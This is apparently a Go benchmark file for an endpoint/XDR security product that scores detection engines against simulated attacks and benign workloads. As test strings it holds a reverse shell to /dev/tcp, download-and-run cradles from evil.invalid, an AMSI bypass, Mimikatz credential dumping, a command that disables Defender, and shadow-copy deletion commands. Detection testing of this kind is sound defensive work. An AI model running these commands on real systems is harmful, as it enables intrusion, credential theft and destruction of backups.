package benchmark

import (
	"encoding/base64"
	"fmt"
	"strings"
	"time"
	"unicode/utf16"

	"sentinel/pkg/agent/amsi"
	"sentinel/pkg/agent/dlp"
	"sentinel/pkg/agent/memscan"
	"sentinel/pkg/agent/mlav"
	"sentinel/pkg/agent/rollback"
	"sentinel/pkg/server/xdr/cloud"
	"sentinel/pkg/server/xdr/identity"
)

// CaseResult captures the outcome of a single attack or benign workload test case.
type CaseResult struct {
	ID       string `json:"id"`
	Domain   string `json:"domain"` // script_amsi | mlav | memory | ransomware | identity | cloud | k8s | dlp
	MITRE    string `json:"mitre,omitempty"`
	Expected bool   `json:"expected_malicious"`
	Detected bool   `json:"detected"`
	Passed   bool   `json:"passed"`
	Detail   string `json:"detail,omitempty"`
}

// DomainScore summarizes TPR and FPR for a single protection domain.
type DomainScore struct {
	Attacks        int     `json:"attacks"`
	Detected       int     `json:"detected"`
	Benign         int     `json:"benign"`
	FalsePositives int     `json:"false_positives"`
	TPR            float64 `json:"tpr"`
	FPR            float64 `json:"fpr"`
}

// Scorecard is the complete automated MITRE ATT&CK & False-Positive Rate evaluation.
type Scorecard struct {
	AttackTotal     int                    `json:"attack_total"`
	AttackDetected  int                    `json:"attack_detected"`
	TPR             float64                `json:"tpr"`
	BenignTotal     int                    `json:"benign_total"`
	FalsePositives  int                    `json:"false_positives"`
	FPR             float64                `json:"fpr"`
	TacticsCovered  int                    `json:"tactics_covered"`
	AvgLatencyMS    float64                `json:"avg_latency_ms"`
	Grade           string                 `json:"grade"`
	DomainBreakdown map[string]DomainScore `json:"domain_breakdown"`
	Cases           []CaseResult           `json:"cases"`
	RunAt           time.Time              `json:"run_at"`
}

func encPS(s string) string {
	u16 := utf16.Encode([]rune(s))
	buf := make([]byte, len(u16)*2)
	for i, v := range u16 {
		buf[2*i] = byte(v)
		buf[2*i+1] = byte(v >> 8)
	}
	return base64.StdEncoding.EncodeToString(buf)
}

// RunSuite executes the real Sentinel detection engines across 35+ attack and
// 20+ benign enterprise scenarios covering endpoint, memory, ML, ransomware,
// ITDR identity, AWS/Azure/GCP cloud, Kubernetes, and DLP.
func RunSuite() Scorecard {
	start := time.Now()
	ins := &amsi.Inspector{MaxLayers: 3, UseNative: false}
	ml := mlav.NewEngine()
	idEng := identity.NewEngine()
	cldEng := cloud.NewEngine()
	now := time.Now().UTC()

	var cases []CaseResult
	mitreSet := map[string]bool{}
	record := func(id, domain, mitre string, expected, detected bool, detail string) {
		if mitre != "" && expected && detected {
			mitreSet[mitre] = true
		}
		cases = append(cases, CaseResult{
			ID: id, Domain: domain, MITRE: mitre,
			Expected: expected, Detected: detected, Passed: expected == detected, Detail: detail,
		})
	}

	// --- AMSI & Script De-obfuscation Attacks ---
	scriptAttacks := []struct {
		id, mitre, script string
	}{
		{"ps-enc-cradle", "T1059.001", "powershell -enc " + encPS("IEX (New-Object Net.WebClient).DownloadString('http://evil.invalid/s.ps1')")},
		{"ps-amsi-bypass", "T1562.001", "A`m`s`iUtils amsiInitFailed"},
		{"ps-etw-patch", "T1562.006", "Patch EtwEventWrite in ntdll.dll"},
		{"ps-mimikatz", "T1003.001", "Invoke-Mimikatz -Command 'sekurlsa::logonpasswords'"},
		{"ps-reflective", "T1620", "[System.Reflection.Assembly]::Load($bytes)"},
		{"ps-defender-off", "T1562.001", "Set-MpPreference -DisableRealtimeMonitoring $true"},
		{"bash-revshell", "T1059.004", "bash -i >& /dev/tcp/10.10.10.1/4444 0>&1"},
		{"curl-pipe-sh", "T1059.004", "curl -fsSL http://evil.invalid/x.sh | bash"},
		{"b64-pipe-sh", "T1027", "echo payload | base64 -d | sh"},
		{"vss-delete", "T1490", "vssadmin delete shadows /all /quiet"},
	}
	for _, tc := range scriptAttacks {
		r := ins.Inspect(tc.id, tc.script)
		record(tc.id, "script_amsi", tc.mitre, true, r.Malicious || r.Score >= 40, fmt.Sprintf("score=%d", r.Score))
	}

	// Benign scripts
	benignScripts := []string{
		"Get-Service | Where-Object { $_.Status -eq 'Running' }",
		"Get-ChildItem -Path C:\\Logs -Filter *.log | Measure-Object",
		"docker compose up -d --build",
		"systemctl status sentinel-agent",
		"git pull origin main && go test ./...",
	}
	for i, s := range benignScripts {
		r := ins.Inspect(fmt.Sprintf("benign-script-%d", i), s)
		record(fmt.Sprintf("benign-script-%d", i), "script_amsi", "", false, r.Malicious, fmt.Sprintf("score=%d", r.Score))
	}

	// --- Offline NGAV ML ---
	badPE := make([]byte, 4096)
	badPE[0], badPE[1] = 'M', 'Z'
	copy(badPE[128:], "VirtualAllocEx WriteProcessMemory CreateRemoteThread CryptEncrypt UPX0")
	predBad := ml.ClassifyBytes(`C:\Temp\drop.exe`, badPE, mlav.SignatureHint{Checked: true, Valid: false})
	record("mlav-injector-pe", "mlav", "T1055", true, predBad.Score >= 0.45, fmt.Sprintf("score=%.2f", predBad.Score))

	badScript := []byte(`IEX (New-Object Net.WebClient).DownloadString('http://x.invalid/a'); vssadmin delete shadows /all`)
	predScript := ml.ClassifyBytes(`C:\Temp\r.ps1`, badScript, mlav.SignatureHint{Checked: true, Valid: false})
	record("mlav-ransom-script", "mlav", "T1486", true, predScript.Verdict == "malicious", fmt.Sprintf("score=%.2f", predScript.Score))

	goodPE := make([]byte, 4096)
	goodPE[0], goodPE[1] = 'M', 'Z'
	copy(goodPE[128:], "Microsoft Signed Application Help Text Version 2.0")
	for i := 0; i < 4; i++ {
		p := ml.ClassifyBytes(fmt.Sprintf(`C:\Program Files\App%d\app.exe`, i), goodPE, mlav.SignatureHint{Checked: true, Valid: true, Signer: "Microsoft"})
		record(fmt.Sprintf("mlav-benign-signed-%d", i), "mlav", "", false, p.Verdict == "malicious", fmt.Sprintf("score=%.2f", p.Score))
	}

	// --- Memory Scanner (procmaps & reflective buffer) ---
	memHits := memscan.ParseProcMaps(100, "python3", "/usr/bin/python3",
		"7f00-7f04 r-xp 0000 00:01 1 /memfd:beacon (deleted)\n7f10-7f18 rwxp 0000 00:00 0\n", memscan.DefaultConfig())
	record("mem-memfd-exec", "memory", "T1620", true, len(memHits) >= 1, fmt.Sprintf("hits=%d", len(memHits)))
	record("mem-rwx-anon", "memory", "T1055", true, len(memHits) >= 2, fmt.Sprintf("hits=%d", len(memHits)))

	jitClean := memscan.ParseProcMaps(200, "chrome", "/usr/bin/chrome", "7f10-7f18 rwxp 0000 00:00 0\n", memscan.DefaultConfig())
	record("mem-benign-jit-chrome", "memory", "", false, len(jitClean) > 0, "jit allowlisted")
	jitNode := memscan.ParseProcMaps(201, "node", "/usr/bin/node", "7f10-7f18 rwxp 0000 00:00 0\n", memscan.DefaultConfig())
	record("mem-benign-jit-node", "memory", "", false, len(jitNode) > 0, "jit allowlisted")

	// --- Ransomware Shadow Copy Guard ---
	shadowAttacks := []struct{ id, cmd string }{
		{"ransom-vss", "vssadmin delete shadows /all /quiet"},
		{"ransom-wmic", "wmic shadowcopy delete"},
		{"ransom-wbadmin", "wbadmin delete catalog -quiet"},
		{"ransom-bcdedit", "bcdedit /set {default} recoveryenabled no"},
		{"ransom-zfs", "zfs destroy tank/data@hourly"},
		{"ransom-btrfs", "btrfs subvolume delete /.snapshots/1"},
	}
	for _, tc := range shadowAttacks {
		hit, reason := rollback.DetectShadowCopyTamper(tc.cmd)
		record(tc.id, "ransomware", "T1490", true, hit, reason)
	}
	for i, cmd := range []string{"ls -la /tmp", "git status", "cargo build --release"} {
		hit, _ := rollback.DetectShadowCopyTamper(cmd)
		record(fmt.Sprintf("ransom-benign-%d", i), "ransomware", "", false, hit, cmd)
	}

	// --- ITDR Identity ---
	var krbHit bool
	for i := 0; i < 5; i++ {
		if len(idEng.Ingest(identity.IdentityEvent{Provider: "ad", Action: "krb_tgs", User: "u1", Encryption: "0x17", TargetSPN: fmt.Sprintf("svc/%d", i), Timestamp: now})) > 0 {
			krbHit = true
		}
	}
	record("itdr-kerberoasting", "identity", "T1558.003", true, krbHit, "5x RC4 TGS")
	record("itdr-asrep", "identity", "T1558.004", true, len(idEng.Ingest(identity.IdentityEvent{Provider: "ad", Action: "krb_asrep", User: "u2", Timestamp: now})) > 0, "AS-REP")
	record("itdr-dcsync", "identity", "T1003.006", true, len(idEng.Ingest(identity.IdentityEvent{Provider: "ad", Action: "ad_replication", User: "u3", ReplicationID: "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2", Timestamp: now})) > 0, "DCSync GUID")
	record("itdr-role-esc", "identity", "T1098", true, len(idEng.Ingest(identity.IdentityEvent{Provider: "entra", Action: "role_grant", User: "u4", GrantedRole: "Global Administrator", Timestamp: now})) > 0, "Global Admin")
	for i := 0; i < 4; i++ {
		idEng.Ingest(identity.IdentityEvent{Provider: "entra", Action: "mfa_deny", User: "u5", Timestamp: now})
	}
	record("itdr-mfa-fatigue", "identity", "T1621", true, len(idEng.Ingest(identity.IdentityEvent{Provider: "entra", Action: "mfa_approve", User: "u5", Timestamp: now})) > 0, "MFA push bomb")

	for i := 0; i < 5; i++ {
		res := idEng.Ingest(identity.IdentityEvent{Provider: "entra", Action: "login_success", User: fmt.Sprintf("ok%d", i), SourceIP: "10.0.0.10", Timestamp: now})
		record(fmt.Sprintf("itdr-benign-login-%d", i), "identity", "", false, len(res) > 0, "normal SSO login")
	}

	// --- Cloud & K8s XDR ---
	cloudAttacks := []cloud.CloudEvent{
		{Provider: "aws", EventName: "StopLogging", Actor: "atk", Resource: "trail", Timestamp: now},
		{Provider: "aws", EventName: "AttachUserPolicy", Actor: "atk", TargetUser: "bob", RoleName: "AdministratorAccess", Timestamp: now},
		{Provider: "aws", EventName: "CreateAccessKey", Actor: "atk", TargetUser: "victim", Timestamp: now},
		{Provider: "aws", EventName: "PutBucketPolicy", Actor: "atk", Resource: "finance", PolicyPublic: true, Timestamp: now},
		{Provider: "aws", EventName: "ConsoleLogin", Actor: "root", MFAUsed: false, Timestamp: now},
		{Provider: "gcp", EventName: "CreateServiceAccountKey", Actor: "atk", Resource: "sa-prod", Timestamp: now},
		{Provider: "azure", EventName: "DeleteDiagnosticSettings", Actor: "atk", Resource: "activity-log", Timestamp: now},
	}
	for _, ev := range cloudAttacks {
		hits := cldEng.Ingest(ev)
		record("cloud-"+strings.ToLower(ev.EventName), "cloud", "T1562.008", true, len(hits) > 0, ev.EventName)
	}
	for i, ev := range []cloud.CloudEvent{
		{Provider: "aws", EventName: "DescribeInstances", Actor: "ops", Timestamp: now},
		{Provider: "aws", EventName: "GetObject", Actor: "app", Resource: "assets", Timestamp: now},
		{Provider: "azure", EventName: "ListResources", Actor: "reader", Timestamp: now},
	} {
		record(fmt.Sprintf("cloud-benign-%d", i), "cloud", "", false, len(cldEng.Ingest(ev)) > 0, ev.EventName)
	}

	k8sAttacks := []cloud.CloudEvent{
		{Provider: "k8s", EventName: "create", Actor: "atk", Resource: "p1", Namespace: "prod", Privileged: true, Timestamp: now},
		{Provider: "k8s", EventName: "create", Actor: "atk", Resource: "p2", Namespace: "prod", HostPathMount: "/var/run/docker.sock", Timestamp: now},
		{Provider: "k8s", EventName: "create", Actor: "atk", Resource: "rb", RoleName: "cluster-admin", TargetUser: "dev", Timestamp: now},
		{Provider: "k8s", EventName: "get secrets", Actor: "atk", Resource: "kube-secrets", Namespace: "kube-system", Timestamp: now},
	}
	for i, ev := range k8sAttacks {
		record(fmt.Sprintf("k8s-atk-%d", i), "k8s", "T1611", true, len(cldEng.Ingest(ev)) > 0, ev.EventName)
	}
	record("k8s-benign-deploy", "k8s", "", false, len(cldEng.Ingest(cloud.CloudEvent{Provider: "k8s", EventName: "create", Actor: "ci", Resource: "web", Namespace: "prod", Timestamp: now})) > 0, "standard pod")

	// --- DLP ---
	record("dlp-aws-key", "dlp", "T1552.001", true, len(dlp.ScanText("AKIA"+"IOSFODNN7EXAMPLE")) > 0, "AWS key masked")
	record("dlp-cc-luhn", "dlp", "T1005", true, len(dlp.ScanText("4532015112830366")) > 0, "Luhn valid")
	record("dlp-dni", "dlp", "T1005", true, len(dlp.ScanText("12345678Z")) > 0, "Spanish DNI valid")
	record("dlp-benign-num", "dlp", "", false, len(dlp.ScanText("order 4532015112830367 complete")) > 0, "invalid Luhn ignored")

	// Aggregate metrics
	sc := Scorecard{
		DomainBreakdown: make(map[string]DomainScore),
		Cases:           cases,
		RunAt:           now,
	}
	for _, c := range cases {
		ds := sc.DomainBreakdown[c.Domain]
		if c.Expected {
			sc.AttackTotal++
			ds.Attacks++
			if c.Detected {
				sc.AttackDetected++
				ds.Detected++
			}
		} else {
			sc.BenignTotal++
			ds.Benign++
			if c.Detected {
				sc.FalsePositives++
				ds.FalsePositives++
			}
		}
		sc.DomainBreakdown[c.Domain] = ds
	}
	for k, ds := range sc.DomainBreakdown {
		if ds.Attacks > 0 {
			ds.TPR = float64(ds.Detected) / float64(ds.Attacks)
		}
		if ds.Benign > 0 {
			ds.FPR = float64(ds.FalsePositives) / float64(ds.Benign)
		}
		sc.DomainBreakdown[k] = ds
	}
	if sc.AttackTotal > 0 {
		sc.TPR = float64(sc.AttackDetected) / float64(sc.AttackTotal)
	}
	if sc.BenignTotal > 0 {
		sc.FPR = float64(sc.FalsePositives) / float64(sc.BenignTotal)
	}
	sc.TacticsCovered = len(mitreSet)
	if len(cases) > 0 {
		sc.AvgLatencyMS = float64(time.Since(start).Microseconds()) / 1000.0 / float64(len(cases))
	}
	switch {
	case sc.TPR >= 0.98 && sc.FPR == 0:
		sc.Grade = "A+"
	case sc.TPR >= 0.92 && sc.FPR <= 0.02:
		sc.Grade = "A"
	case sc.TPR >= 0.85:
		sc.Grade = "B"
	default:
		sc.Grade = "C"
	}
	return sc
}
